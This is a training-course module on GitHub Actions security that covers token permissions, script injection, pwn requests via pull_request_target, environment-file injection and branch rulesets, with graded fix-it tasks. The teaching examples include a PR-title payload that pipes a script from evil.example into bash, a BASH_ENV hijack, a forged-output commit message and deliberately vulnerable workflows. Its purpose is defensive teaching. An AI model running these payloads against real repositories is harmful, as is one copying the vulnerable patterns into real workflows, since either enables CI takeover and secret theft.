# Module 03: Permissions and security

**Goal:** know what a workflow is allowed to do, who can influence it, and how attacks on CI actually happen, so you can design workflows that stay safe even when strangers open pull requests.

**You will learn:** the `GITHUB_TOKEN` and `permissions`, which actions a repository allows, script injection, why `pull_request_target` is dangerous and what to use instead, artifacts as untrusted input, and protecting a branch with a ruleset.

**Tasks:** 03.1 ⭐ (10), 03.2 ⭐⭐⭐ (35), 03.3 ⭐⭐⭐ (35), 03.4 ⭐⭐ (20), then an optional quiz (up to 8 bonus points).

**Playground:** [`playground/`](playground/) holds `slug.mjs` with tests. You write no code there: task 03.3 runs the tests, and the `paths:` filters of 03.1 and 03.3 point at this folder. The only file you add is `ruleset.json` (task 03.4).

> From this module on, the CI hygiene check enforces three new rules (section 6) on **all** your workflows, including the ones from modules 01 and 02. Your first PR here will need to update them. That is intended: in a real codebase, a new security standard applies to old code too.

---

## 1. Think like an attacker

A CI system is attractive to attackers because it holds **credentials** (tokens, secrets, cloud keys) and **runs code** from many people. Almost every real-world CI compromise is one of these:

1. **Script injection:** text an attacker controls (a PR title, a branch name) is pasted into a shell script and executed.
2. **Pwn request:** a privileged workflow runs code from an untrusted PR (section 4).
3. **Over-privileged token:** a token that can write everything turns a small bug into a full repository takeover.
4. **Compromised dependency:** a third-party action or npm package is hijacked (module 07).

The defences are boring and effective: least privilege, never execute untrusted input, and keep privileged and unprivileged work apart.

📖 [Secure use reference](https://docs.github.com/en/actions/reference/security/secure-use), [Compromised runners](https://docs.github.com/en/actions/concepts/security/compromised-runners#potential-impact-of-a-compromised-runner)

## 2. The `GITHUB_TOKEN`

At the start of each job, GitHub creates a short-lived token for this repository, available as `${{ github.token }}` or `${{ secrets.GITHUB_TOKEN }}`. It expires when the job ends, or after 24 hours at most (a job on a GitHub-hosted runner is stopped after 6 hours anyway). Actions such as `actions/checkout` use it automatically; the `gh` CLI reads it from the `GH_TOKEN` environment variable.

### `permissions`

What the token can do is set by `permissions`, per scope (`contents`, `pull-requests`, `issues`, `actions`, `checks`, `statuses`, `packages`, `id-token`, ...), each `read`, `write` or `none`. `id-token: write` is special: it lets a job request an OIDC token to sign in to other services without stored secrets (module 08, [Environments and OIDC](../08-capstone-changelog/README.md#environments-and-oidc-secretless-publishing)).

```yaml
permissions: {}                 # top level: nothing at all by default

jobs:
  test:
    permissions:
      contents: read            # enough for checkout
  comment:
    permissions:
      pull-requests: write      # this job, and only this job, may comment
```

Rules worth memorising:

- If you set `permissions` at all, **every scope you do not list becomes `none`** (except `metadata`, which is always read).
- Job-level `permissions` **replace** the top-level ones for that job; they do not merge.
- The repository setting **Workflow permissions** decides the default when a workflow sets nothing (see below). Keep it on **read**, and declare what you need in YAML, where reviewers can see it.
- For PRs from forks, the token is read-only no matter what you ask for.

### The repository default: Workflow permissions

You set this once per repository (step 3 of the course's Getting started). In the web UI: **Settings** → **Actions** → **General** → **Workflow permissions**.

| Option | When a workflow has no `permissions:` |
| --- | --- |
| **Read and write permissions** | The token may write almost everywhere: push, comment, create releases... |
| **Read repository contents and packages permissions** | The token may only read `contents` and `packages`. GitHub's default for new repositories in a personal account. |
| **Allow GitHub Actions to create and approve pull requests** (checkbox) | Off by default. When on, the token can open PRs and submit approving reviews, so a workflow could satisfy a required review without a human. Leave it off unless a workflow really must open PRs. |

The same setting through the REST API:

```bash
gh api "repos/{owner}/{repo}/actions/permissions/workflow"          # read it
gh api -X PUT "repos/{owner}/{repo}/actions/permissions/workflow" \
  -f default_workflow_permissions=read -F can_approve_pull_request_reviews=false
```

A `permissions:` block in YAML overrides this default, up or down. The setting is only about the token: it does not decide which secrets a workflow can read. In an organization the repository inherits the organization's setting, and an organization (or enterprise) set to read-only caps what repositories can choose.

### Which actions may run: Actions permissions

At the top of the same page (**Settings** → **Actions** → **General**) is **Actions permissions**. It is not about the token. It decides whose actions and reusable workflows a `uses:` line may name:

| Option | What `uses:` may name |
| --- | --- |
| **Allow all actions and reusable workflows** | Any public action, by any author. The default. |
| **Disable actions** | Nothing: no workflow runs at all. |
| **Allow OWNER actions and reusable workflows** | Only what is in repositories of the same owner (you or your organization). This blocks `actions/checkout` too. |
| **Allow OWNER, and select non-OWNER, actions and reusable workflows** | The owner's, plus what you allow: **actions created by GitHub** (the `actions` and `github` organizations), **Marketplace verified creators**, and a list of patterns such as `owner/repo@*`. |

If a workflow names an action that is not allowed, its run fails with an error that names the action.

**What it protects from.** Compromised or careless third-party actions (point 4 in section 1): nobody can add an unknown author's action to a workflow without an administrator allowing it first.

**What it does not do.** "Allow all" does not mean that anyone may change your workflows, and a stricter option does not stop a hostile pull request. A PR can add or edit a workflow file, and on `pull_request` GitHub runs the PR's version of it. The setting checks only `uses:`, while a `run:` step can download and execute anything. Other things protect you there:

- a PR from a fork gets a read-only token and no secrets ([module 01, `pull_request`](../01-workflow-basics/README.md#pull_request));
- in a public repository, a first-time contributor's workflows wait until someone with write access approves the run. **Approval for running fork pull request workflows from contributors**, on the same page, can extend this to all external contributors. In a private repository, workflows from fork PRs run only if you turn on **Run workflows from fork pull requests**;
- the changed file starts to work for everyone only after a merge, so review changes in `.github/` like code.

**A good choice, also for your copy of the course (optional, course-check does not check this):** the last option with only **Allow actions created by GitHub** checked. Every external action in this course comes from `actions` or `github`. When you need another one, read its code and add it to the list (GitHub's REST reference says that the list applies only to public repositories). Through the REST API:

```bash
gh api -X PUT "repos/{owner}/{repo}/actions/permissions" -F enabled=true -f allowed_actions=selected
gh api -X PUT "repos/{owner}/{repo}/actions/permissions/selected-actions" -F github_owned_allowed=true -F verified_allowed=false
gh api "repos/{owner}/{repo}/actions/permissions"   # check: "selected"
```

Leave **Require actions to be pinned to a full-length commit SHA** off in your copy: the course's own workflows use tags such as `actions/checkout@v7`, so they would stop working. [Module 07, section 5](../07-organizing-ci/README.md#5-why-pin-actions-at-all) explains pinning.

📖 [Managing GitHub Actions permissions for your repository](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/enabling-features-for-your-repository/managing-github-actions-settings-for-a-repository#managing-github-actions-permissions-for-your-repository), [Allowing select actions and reusable workflows to run](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/enabling-features-for-your-repository/managing-github-actions-settings-for-a-repository#allowing-select-actions-and-reusable-workflows-to-run), [Controlling changes from forks to workflows in public repositories](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/enabling-features-for-your-repository/managing-github-actions-settings-for-a-repository#controlling-changes-from-forks-to-workflows-in-public-repositories), [REST: set allowed actions](https://docs.github.com/en/rest/actions/permissions#set-allowed-actions-and-reusable-workflows-for-a-repository)

### Don't leave the token on disk: `persist-credentials`

`actions/checkout` saves the token on disk by default, so that a later `git push` works (module 06 uses that). Since `actions/checkout@v6` it is in a separate credentials file under `$RUNNER_TEMP`, and the clone's git config points to that file (older versions wrote it into `.git/config` itself). Either way, every later step in the job can read it, including npm install scripts and other third-party code. If the job does not push, turn it off:

```yaml
- uses: actions/checkout@v7
  with:
    persist-credentials: false
```

📖 [actions/checkout: usage](https://github.com/actions/checkout#usage), [Secrets: how secrets work](https://docs.github.com/en/actions/concepts/security/secrets#how-secrets-work)

### What the token cannot do

Events caused by the `GITHUB_TOKEN` **do not start new workflow runs**. The exceptions: `workflow_dispatch` and `repository_dispatch` events sent with it through the API do start runs, and when it opens, reopens or updates a PR (a push to the PR's branch included), `pull_request` runs are created but **wait for approval**: the PR shows **Approve workflows to run**. This prevents infinite loops: a bot that pushes with `GITHUB_TOKEN` does not re-trigger CI by itself. It also means such pushes are not checked until someone approves the runs. Module 06 deals with this.

📖 [About the GITHUB_TOKEN](https://docs.github.com/en/actions/concepts/security/github_token#about-the-github_token), [When GITHUB_TOKEN triggers workflow runs](https://docs.github.com/en/actions/concepts/security/github_token#when-github_token-triggers-workflow-runs), [`permissions`](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax#permissions), [Modifying the permissions for the GITHUB_TOKEN](https://docs.github.com/en/actions/tutorials/authenticate-with-github_token#modifying-the-permissions-for-the-github_token), [Setting the permissions of the GITHUB_TOKEN for your repository](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/enabling-features-for-your-repository/managing-github-actions-settings-for-a-repository#setting-the-permissions-of-the-github_token-for-your-repository), [REST: set default workflow permissions](https://docs.github.com/en/rest/actions/permissions#set-default-workflow-permissions-for-a-repository)

## 3. Script injection

You met the rule in module 01. Here is why it matters. Given

```yaml
- run: echo "Checking ${{ github.event.pull_request.title }}"
```

a PR titled `x"; curl -sSf https://evil.example/s | bash; echo "` produces this script, which bash happily runs:

```bash
echo "Checking x"; curl -sSf https://evil.example/s | bash; echo ""
```

That code runs with the job's token and every secret in its environment.

**Untrusted** means: anything a person without write access can set. Titles and bodies of PRs, issues and comments, branch names (`github.head_ref`), commit messages and author names, review bodies. Numbers and SHAs are safe.

The fix is always the same: let GitHub put the value in an **environment variable**, and let the shell read the variable, quoted.

```yaml
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "Checking $TITLE"
```

The same applies to `actions/github-script`: `script:` is JavaScript source, and `"${{ github.event.pull_request.title }}"` inside it is JavaScript injection. Read `context.payload.pull_request.title` or `process.env.TITLE` instead.

actionlint already warns about the most common cases; the course's hygiene check adds the rest.

📖 [Script injections](https://docs.github.com/en/actions/concepts/security/script-injections#understanding-the-risk-of-script-injections), [Good practices for mitigating script injection attacks](https://docs.github.com/en/actions/reference/security/secure-use#good-practices-for-mitigating-script-injection-attacks), [actions/github-script](https://github.com/actions/github-script)

### Environment files are an injection point too

`$GITHUB_ENV` and `$GITHUB_OUTPUT` are plain text files that GitHub reads line by line after the step ([module 02, section 3](../02-contexts-and-expressions/README.md#between-steps-github_output-and-github_env)). It cannot tell which lines your script meant to write and which came from inside somebody's text. So quoting the variable in the shell is not enough here.

**`$GITHUB_ENV`: never write untrusted text to it.** A newline in the text starts a new line in the file, and that line sets a variable of the attacker's choice for every later step. For example, `BASH_ENV=./evil.sh` makes bash run `evil.sh`, a file from the checked-out PR, before each later `run:` script. (GitHub refuses `NODE_OPTIONS` in this file for the same reason, but not every dangerous name.)

**`$GITHUB_OUTPUT`: use a random marker for untrusted text of several lines.** Take a job that puts the PR's commit messages into the job summary. The messages are not in the event payload, so one step asks the API for them and a later step prints them. The first version uses the fixed marker `EOF` from [module 02](../02-contexts-and-expressions/README.md#several-lines-in-one-output):

```yaml
# ❌ the marker is known in advance
- id: commits
  env:
    GH_TOKEN: ${{ github.token }}
    PR: ${{ github.event.pull_request.number }}
  run: |
    messages=$(gh api "repos/$GITHUB_REPOSITORY/pulls/$PR/commits" --jq '.[].commit.message')
    {
      echo "messages<<EOF"
      printf '%s\n' "$messages"
      echo "EOF"
    } >> "$GITHUB_OUTPUT"
- env:
    MESSAGES: ${{ steps.commits.outputs.messages }}
  run: printf '%s\n' "$MESSAGES" >> "$GITHUB_STEP_SUMMARY"
```

GitHub reads the value from the line after `messages<<EOF` up to the **first** line that is exactly `EOF`. That works as long as no message contains such a line.

**The attack.** The PR's author writes the commit messages, and a message can have many lines. They read your workflow, see `EOF`, and commit with this message:

```text
Fix a typo
EOF
skip_tests=true
rest<<EOF
```

After the step, `$GITHUB_OUTPUT` contains:

```text
messages<<EOF        ← your script
Fix a typo           ← the attacker's text from here...
EOF                  ← ends "messages" early
skip_tests=true      ← a new output
rest<<EOF            ← ...to here: opens another value, so that your last line fits
EOF                  ← your script
```

GitHub now sees an output `skip_tests` that your script never wrote. If the same script writes `skip_tests=true` for PRs that change only documentation, and a later step has `if: steps.commits.outputs.skip_tests != 'true'`, the attacker has just switched your tests off.

**The fix** is a marker that nobody can know when they write the commit message, because the step makes it up during the run. Only the script of the first step changes:

```bash
# ✅ a new marker in every run
messages=$(gh api "repos/$GITHUB_REPOSITORY/pulls/$PR/commits" --jq '.[].commit.message')
marker="EOF_$(openssl rand -hex 8)"        # for example EOF_ca43a8f7cfe08abf
{
  echo "messages<<$marker"
  printf '%s\n' "$messages"
  echo "$marker"
} >> "$GITHUB_OUTPUT"
```

The attacker's `EOF` is now an ordinary line of the text, and `skip_tests=true` stays inside `messages`.

Often you can avoid the problem: do not put the text into an output at all. If it is in the event payload (a PR title or body), give it through `env` straight to the step that needs it. If a step had to fetch it, write it to a file in `$RUNNER_TEMP`, which later steps of the job can read.

**Where you will meet this in the course:** no task requires a random marker. Hint 1 of task 07.3 uses a multiline output for a list of your own files, where a fixed marker is enough. Modules 05 and 08 work with PR descriptions, which are untrusted, and pass them through `env` and files instead of outputs.

📖 [Multiline strings](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-commands#multiline-strings), [Environment files](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-commands#environment-files)

## 4. `pull_request_target` and pwn requests

A common wish: "run the tests of every PR, including forks, and **comment** the result". Commenting needs a write token, fork PRs on `pull_request` do not get one, so people switch to `pull_request_target`, which has a write token and secrets. Then they check out the PR's code to test it:

```yaml
on: pull_request_target
jobs:
  test:
    steps:
      - uses: actions/checkout@v7
        with:
          ref: ${{ github.event.pull_request.head.sha }}   # 💥 attacker's code
      - run: npm install && npm test                      # 💥 runs it with write token + secrets
```

The attacker edits `package.json` so that `npm install` runs their script. Game over. This pattern has compromised large open-source projects; it is called a **pwn request**.

`npm install` is not the only way in. Any tool that reads the checked-out PR files can run code from them: a linter loads its config and plugins from the PR (an `eslint.config.js` is JavaScript), and test runners and build tools do the same. "We only run a linter over the PR" is still a pwn request.

Since v7 (and, since July 20, 2026, in every supported major version through its floating tag, such as `@v6`), `actions/checkout` refuses to check out fork PR code in `pull_request_target` and `workflow_run` unless you set `allow-unsafe-pr-checkout: true`. Treat it as a safety net, not as the fix: it does not stop PRs from branches of the same repository, or PR code fetched another way (`git fetch`, a downloaded tarball).

### The safe design: split privileged and unprivileged work

1. **Workflow A** on `pull_request`: no secrets, read-only token. Runs the untrusted code (tests). Saves results as an **artifact**.
2. **Workflow B** on `workflow_run` (when A completes): runs on the default branch's code, with the write token it needs. Downloads A's artifact, **treats it as untrusted data** (validates every field), and comments. It never checks out or runs PR code.

`workflow_run` only triggers from workflow files on the default branch, so you can only see B work after merging.

Why pass the PR number through the artifact? The `workflow_run` event has no `github.event.pull_request`, and `github.event.workflow_run.pull_requests` is **empty for PRs from forks**. So A writes the number into its artifact, and B validates it like any other untrusted data.

| `github.event.workflow_run.` | Use |
| --- | --- |
| `id` | `run-id` for `actions/download-artifact` |
| `event` | `'pull_request'`: the run came from a PR |
| `conclusion` | `'success'`, `'failure'`, ... |
| `head_sha` | the commit A tested |

When is `pull_request_target` fine? When the job never touches PR code: adding labels based on the PR's metadata, or a welcome comment. Since December 2, 2026, public repositories on github.com also block it by default: such a workflow runs only if an Actions event policy explicitly allows it, which makes every use a deliberate decision.

📖 [`pull_request_target`](https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows#pull_request_target), [`workflow_run`](https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows#workflow_run), [Mitigating the risks of untrusted code checkout](https://docs.github.com/en/actions/reference/security/secure-use#mitigating-the-risks-of-untrusted-code-checkout), [actions/checkout v7 notes](https://github.com/actions/checkout#checkout-v7), [actions/upload-artifact](https://github.com/actions/upload-artifact), [actions/download-artifact: downloading from other workflow runs](https://github.com/actions/download-artifact#download-artifacts-from-other-workflow-runs-or-repositories)

## 5. Protecting branches with rulesets

Checks only matter if they are **required**. A **ruleset** enforces rules on branches:

| Rule | Effect |
| --- | --- |
| Restrict deletions | Nobody deletes the branch |
| Block force pushes | History cannot be rewritten |
| Require a pull request before merging | No direct pushes; optional required approvals |
| Require status checks to pass | Named checks (job names, like `course-check`) must be green before merging |

Each ruleset has an **enforcement status** (`active`, `evaluate` for dry runs on some plans, `disabled`) and a **bypass list**: roles, teams or GitHub Apps that may skip the rules. On github.com, rulesets work on public repositories for free, and on private ones with GitHub Pro, Team or Enterprise.

Two practical traps:

- **Required checks and path filters:** a required check whose workflow is skipped by `paths` never reports, and the PR waits forever. Required checks should always run (filter inside the job instead), or be skipped by `if`, which reports success.
- **Bots:** once direct pushes are forbidden, a bot that pushes with `GITHUB_TOKEN` is blocked too. The clean fix is a **GitHub App** on the bypass list: the bot authenticates as the App. The course's progress bot supports exactly that, and task 03.4 sets it up. Module 06 explains the App token in depth.

A bypass actor has a **bypass mode**: `always` (any push, any deletion), `pull_request` (only when merging a PR), or `exempt` (rules are skipped silently). Give people `pull_request` where you can. `always` also lets that actor delete the branch, and that can happen by accident: if the repository setting **Automatically delete head branches** is on and the actor merges a PR whose source branch is the protected one, GitHub deletes it. Bots that push directly, like the progress bot, need `always`.

Rulesets can be exported as JSON and imported again, so you can review them like code.

📖 [About rulesets](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets), [Available rules](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/available-rules-for-rulesets#require-status-checks-to-pass-before-merging), [Creating a ruleset](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/creating-rulesets-for-a-repository#creating-a-branch-or-tag-ruleset), [Granting bypass permissions](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/creating-rulesets-for-a-repository#granting-bypass-permissions-for-your-branch-or-tag-ruleset), [REST: rules for a branch](https://docs.github.com/en/rest/repos/rules#get-rules-for-a-branch)

## 6. CI hygiene: new rules

| Rule | What it requires |
| --- | --- |
| `explicit-permissions` | Every workflow has top-level `permissions` with read access at most: `{}`, `read-all`, or scopes set to `read`/`none`. Write scopes go on the job that needs them. |
| `no-untrusted-in-run` | No untrusted expression (see section 3, plus `inputs.*`) inside `run:` or a `github-script` `script:`. |
| `no-pwn-request` | Workflows on `pull_request_target` or `workflow_run` never check out PR code (`ref` from the PR head) and never set `allow-unsafe-pr-checkout`. |

---

## Tasks

Submit each task as a PR into `results` titled `[03.N] ...`, as in [module 01](../01-workflow-basics/README.md#how-to-submit-a-task). Several tasks of this module can go in one PR (`[03.1, 03.2] ...`), or the whole module (`[03] ...`); see [How points are credited](../../README.md#how-points-are-credited). **Any PR that includes 03.2** (alone, with other tasks or as `[03]`) needs the attack payload from 03.2 in its title, for example `[03] Permissions and security "x" $(whoami)`: the 03.2 check looks for `"` and `$(` in the title. In each job, use only the actions that the task names, plus `actions/setup-node` where the job runs `node` or `npm`: the hygiene rule `no-extra-actions` ([module 01, section 9](../01-workflow-basics/README.md#9-ci-hygiene-enforced-from-this-module-on)) checks it.

### 03.1 ⭐ Least-privilege GITHUB_TOKEN (10 points)

1. Add top-level `permissions` ([section 2](#permissions)) to **every** workflow from modules 01 and 02; from this module on, the hygiene check requires them ([section 6](#6-ci-hygiene-new-rules)). Those with a checkout need only `contents: read`; those without one (`m01-hello.yml`, `m01-manual.yml`, `m02-conditions.yml`) do not even need that: `permissions: {}`.
2. While you edit those files, add `persist-credentials: false` under `with:` to every `actions/checkout` step in them ([section 2](#dont-leave-the-token-on-disk-persist-credentials)): none of these jobs pushes, so none needs the token on disk. This step is recommended, course-check does not check it. Leave the `course-*.yml` workflows alone.
3. Create `.github/workflows/m03-token.yml` on `pull_request` for `results`:
   - top-level `permissions: {}`;
   - one job `comment` with `pull-requests: write` and nothing else that writes, and no checkout (it does not need the code);
   - it posts a "sticky" comment on the PR with `gh pr comment` and its flags `--edit-last` and `--create-if-none`: the first run creates the comment, later runs edit the same comment instead of adding new ones. `gh` reads its token from the `GH_TOKEN` environment variable, so map the job's token into `env` as `GH_TOKEN` (Hint 1);
   - a `paths:` filter so it runs only for module 03: `.github/workflows/m03-token.yml` itself (otherwise it would not run on this PR) and `modules/03-permissions-and-security/playground/**`. Without it, every later PR in the course gets this comment, and in module 08 it would overwrite another bot comment.

The grader checks that the comment from `github-actions[bot]` exists.

<details>
<summary>Hint 1: gh in a workflow</summary>

`gh` is preinstalled on GitHub-hosted runners. It needs `GH_TOKEN` in the environment, and without a checkout it does not know the repository: pass `--repo "$GITHUB_REPOSITORY"`. See `gh pr comment --help` for the flags that edit the last comment or create one if none exists.

📖 [`gh pr comment`](https://cli.github.com/manual/gh_pr_comment), [Using GitHub CLI in workflows](https://docs.github.com/en/actions/how-tos/write-workflows/choose-what-workflows-do/use-github-cli)
</details>

<details>
<summary>Hint 2: how to see what a token is allowed to do</summary>

Every job log starts with a **Set up job** section. Expand it and find **GITHUB_TOKEN Permissions**.
</details>

### 03.2 ⭐⭐⭐ Fix a script injection (35 points)

[`vulnerable/m03-greet.yml`](vulnerable/m03-greet.yml) is a real-looking workflow with four injection points and a permission nobody uses. Copy it to `.github/workflows/m03-greet.yml` and fix it:

- no untrusted expression inside any `run:` or `script:`; the PR title, body and branch (`github.event.pull_request.title`, `github.event.pull_request.body`, `github.head_ref`) reach the scripts through `env` ([section 3](#3-script-injection));
- the `github-script` step contains no `${{ }}` at all;
- keep the job id `greet`, the `edited` type in the trigger, and the behaviour: WIP warning, body line count (`wc -l`), branch and title length in the summary;
- remove the write permission.

Then **attack your own fix**: give the PR a title containing a double quote and a command substitution, for example `[03.2] Fix "injection" $(whoami)`. The grader checks that the title contains `"` and `$(` and that the workflow passed. (Try the original file with that title on a throwaway branch if you are curious why.)

<details>
<summary>Hint 1: where to put env</summary>

All four steps need some of the same values. A job-level `env:` keeps it short, but step-level `env:` gives each step only what it needs. Both pass the check.
</details>

<details>
<summary>Hint 2: github-script</summary>

The script receives a `context` object; `context.payload` is the event payload. Environment variables are in `process.env`.
</details>

<details>
<summary>Hint 3: quoting</summary>

`echo "$TITLE"` is safe. `echo $TITLE` is not an injection, but it splits on spaces and expands globs like `*`. Quote every variable.
</details>

### 03.3 ⭐⭐⭐ Fix a pwn request (35 points)

[`vulnerable/pr-preview.yml`](vulnerable/pr-preview.yml) runs PR tests in `pull_request_target` with `write-all` and a secret. Do **not** install it. Replace it with the safe two-workflow design:

**`.github/workflows/m03-pr-tests.yml`** (give it a `name`, for example `PR tests`):

- only `pull_request` for `results`, read-only permissions, with a `paths:` filter on `modules/03-permissions-and-security/playground/**` and `.github/workflows/m03-pr-*.yml` (so the tests, and the comment after them, run only for module 03);
- checks out the code, with `persist-credentials: false` (recommended, not checked): this job runs the PR's code, which could otherwise read the token from the disk ([section 2](#dont-leave-the-token-on-disk-persist-credentials));
- runs only the playground tests: `node --test "modules/03-permissions-and-security/playground/*.test.mjs"` (a bare `node --test` searches the whole repository and picks up the course's own checks);
- writes the PR number and `passed`/`failed` to a file (JSON is fine) and uploads it with `actions/upload-artifact@v7`. Failing tests must still produce the file, so the comment workflow can say "failed", and must still turn the run red. Run the tests in their own step with an `id`, then write the file and upload it in later steps with `if: ${{ !cancelled() }}`, reading the test step's result from `steps.<id>.outcome` (`success` or `failure`). Do not copy the `if`/`else` from `pr-preview.yml`: it records the result but exits with 0, so a PR with broken tests would get a green check.

**`.github/workflows/m03-pr-comment.yml`**:

- `workflow_run` for the tests workflow (by its `name`), `types: [completed]`;
- top-level permissions without any write scope;
- one job with `actions: read` and `pull-requests: write`;
- a job-level `if` on the run that triggered it: that it came from a `pull_request` (`github.event.workflow_run.event == 'pull_request'`). You may also check `github.event.workflow_run.conclusion`, but not only for `'success'`: then a failed test run never gets its "failed" comment;
- **no checkout**;
- downloads the artifact with `actions/download-artifact@v8` (`run-id: ${{ github.event.workflow_run.id }}` and `github-token` are needed to reach another run's artifacts);
- validates the PR number and the result before using them, then comments (with `gh pr comment` or `actions/github-script`). The number must be digits only: the check looks for a `^[0-9]+$` (or `^\d+$`) test, or `Number.isInteger` (Hint 1).

The grader checks both files and that the tests workflow passed. The comment workflow starts working after you merge (see section 4). Your 03.4 PR adds `playground/ruleset.json`; that file is in the playground, so the tests workflow runs on that PR, and the comment appears there. PRs of later modules do not match the `paths`, so they get no comment from it.

<details>
<summary>Hint 1: reading the artifact</summary>

`jq` is preinstalled: `jq -r .pr result.json`. In bash, `[[ "$pr" =~ ^[0-9]+$ ]]` tests for digits only.
</details>

<details>
<summary>Hint 2: why validate?</summary>

Workflow A ran attacker-controlled code, so the attacker could have written anything into the artifact, including `1 --repo victim/repo` or a newline and another command.
</details>

<details>
<summary>Hint 3: checking the comment workflow after the merge</summary>

GitHub cannot run it before the merge: `workflow_run` uses only the file on the default branch. After the merge it starts each time the tests workflow completes, which first happens on your 03.4 PR. Its runs are attached to the latest commit of `results`, so they do not appear among the PR's checks: look in the Actions tab, or `gh run list --workflow m03-pr-comment.yml --limit 3`. If you merge a fix of the comment workflow, you do not need a new PR to try it: **Re-run jobs** on a tests run of an open PR completes the tests workflow again, and that starts the comment workflow from the fixed file.

📖 [`workflow_run`](https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows#workflow_run)
</details>

### 03.4 ⭐⭐ Protect results with a ruleset (20 points)

Make `course-check` actually required, without breaking the progress bot.

1. **Create a GitHub App** for the bot. This is in your **account** settings, not the repository's: your profile picture → **Settings** → **Developer settings** → **GitHub Apps** → **New GitHub App**. No webhook. Repository permissions: **Contents: Read and write**. Install it on this repository only (Hint 1 walks through the form).
2. On the App's settings page (**General**), copy its **Client ID**, and under **Private keys** click **Generate a private key**: the browser downloads a `.pem` file. Store them in this repository, in your copy's folder:
   ```bash
   gh variable set COURSE_BOT_CLIENT_ID --body "<Client ID>" --repo <your-user>/my-ci-course
   gh secret set COURSE_BOT_PRIVATE_KEY --repo <your-user>/my-ci-course < path/to/downloaded-key.pem
   ```
   (or **Settings → Secrets and variables → Actions**, pasting the whole PEM file, including the `BEGIN` and `END` lines). The progress workflow picks them up automatically. Delete the downloaded file afterwards.

   `--repo` matters: these two commands ignore the default repository you set in [step 1 of Getting started](../../README.md#1-make-your-own-copy), and `gh variable set` would try to write to `upstream`, the original course.
3. **Create a branch ruleset** for `results`: repository **Settings** → **Rules** → **Rulesets** → **New ruleset** → **New branch ruleset**. Enforcement **Active**; under **Target branches**, **Add target** → **Include by pattern** → `results`. Rules: restrict deletions, block force pushes, require a pull request (0 approvals), require the status check `course-check`. Under **Bypass list**, **Add bypass** and pick your App.
4. **Export** the ruleset (Settings → Rules → Rulesets → ⋯ → Export) and save it as [`playground/ruleset.json`](playground/) in your PR.

The grader checks the exported JSON, that the rules are live on `results`, and that the App variable and secret exist. After merging, check that `PROGRESS.md` still updates.

<details>
<summary>Hint 1: creating the App</summary>

- **Homepage URL** is required: your repository's URL is fine.
- Under **Webhook**, clear **Active**. The App needs no events.
- **Where can this GitHub App be installed?** *Only on this account*.
- After **Create GitHub App**, open **Install App** in the left menu and install it on this repository. An App that is created but not installed cannot get a token.

📖 [Registering a GitHub App](https://docs.github.com/en/apps/creating-github-apps/registering-a-github-app/registering-a-github-app), [Installing your own GitHub App](https://docs.github.com/en/apps/using-github-apps/installing-your-own-github-app), [Managing private keys](https://docs.github.com/en/apps/creating-github-apps/authenticating-with-a-github-app/managing-private-keys-for-github-apps)
</details>

<details>
<summary>Hint 2: course-check is not in the list of checks</summary>

The ruleset UI suggests checks that ran recently. `course-check` is the job name in `course-check.yml`; type it in if it is not suggested.
</details>

<details>
<summary>Hint 3: the bot stopped working</summary>

Open the latest **Course progress** run. If the push was rejected, the App is not on the bypass list, is not installed on the repository, or lacks Contents write. If the token step was skipped, the variable is missing.
</details>

<details>
<summary>Hint 4: checking the App before you merge</summary>

Run the progress bot by hand: **Actions → Course progress → Run workflow** on `results`, or `gh workflow run course-progress.yml --ref results`. The step **Bot token from the course GitHub App** must run and pass: that proves the variable, the private key and the installation. The bypass is proven only by a push, and the bot pushes only when `PROGRESS.md` changes, so check the run after merging this PR too (Hint 3).
</details>

---

## Practice questions

1. A workflow sets `permissions: { pull-requests: write }` at the top level. Can its jobs check out the repository?
   <details><summary>Answer</summary>Every scope it does not list becomes `none`, including `contents`, so the token cannot read the code. Add `contents: read`, ideally on the job that checks out.</details>

2. Which of these are safe to paste into `run:` directly: `github.event.pull_request.number`, `github.head_ref`, `github.sha`, `github.event.pull_request.body`?
   <details><summary>Answer</summary>The number and the SHA. A branch name and a PR body are chosen by the PR author.</details>

3. Why does `env:` stop script injection, when the same text ends up in the shell?
   <details><summary>Answer</summary>With `${{ }}` in `run:`, the text becomes part of the **script source**. With `env:`, the script source is fixed and the text is only the **value** of a variable; quoted variable expansion never executes it.</details>

4. What makes `pull_request_target` dangerous, and when is it acceptable?
   <details><summary>Answer</summary>It runs with a write token and secrets even for fork PRs. It is dangerous when it checks out or executes PR code. It is acceptable for jobs that only read PR metadata, such as labelling.</details>

5. In the two-workflow design, why must the `workflow_run` workflow validate the artifact?
   <details><summary>Answer</summary>The artifact was produced by a job that ran untrusted code, so its content is attacker-controlled data, now handled by a privileged job.</details>

6. A bot pushes a commit with `GITHUB_TOKEN`. Does your `push` workflow run on it? Why is it designed so?
   <details><summary>Answer</summary>No. Events caused by `GITHUB_TOKEN` do not trigger workflows (except dispatch events), to prevent recursive runs.</details>

7. Your required check's workflow has `paths: ['src/**']`. A PR changes only `README.md`. What happens?
   <details><summary>Answer</summary>The workflow never runs, the required check never reports, and the PR cannot be merged. Always run required checks, or skip with a job `if` (which reports success).</details>

8. After adding a ruleset that requires PRs, why might your bot need a GitHub App instead of `GITHUB_TOKEN`?
   <details><summary>Answer</summary>Direct pushes are now blocked for everyone not on the bypass list. A GitHub App can be added to the bypass list; the built-in `GITHUB_TOKEN` cannot.</details>

### Quiz (optional, up to 8 bonus points)

The practice questions above earn no points. For points, take the module quiz: 8 questions from a bank of 12, different from the ones above, each with one or more correct answers.

```bash
npm run quiz -- 03
```

